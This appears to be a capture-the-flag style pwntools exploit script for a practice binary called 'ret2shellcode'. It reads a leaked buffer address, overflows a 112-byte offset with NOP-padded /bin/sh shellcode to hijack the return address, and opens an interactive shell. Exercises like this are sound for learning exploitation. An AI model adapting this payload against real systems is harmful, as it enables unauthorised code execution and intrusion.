#!/usr/bin/env python3
from pwn import *

context.binary = "./ret2shellcode"
context.arch   = "i386"
context.log_level = "info"

offset    = 112                  # 该程序 buf 到返回地址的偏移
buf2_addr = 0x804c060            # .bss 中全局缓冲 buf2 的地址 (已由 mprotect 改为可执行)

io = process("./ret2shellcode")
io.recvuntil(b"buf2 address: ")
buf2 = int(io.recvline().strip(), 16)
log.success("buf2 -> %#x" % buf2)

shellcode = asm(shellcraft.sh())
payload = shellcode.ljust(offset, b"\x90") + p32(buf2)
io.sendline(payload)
io.interactive()
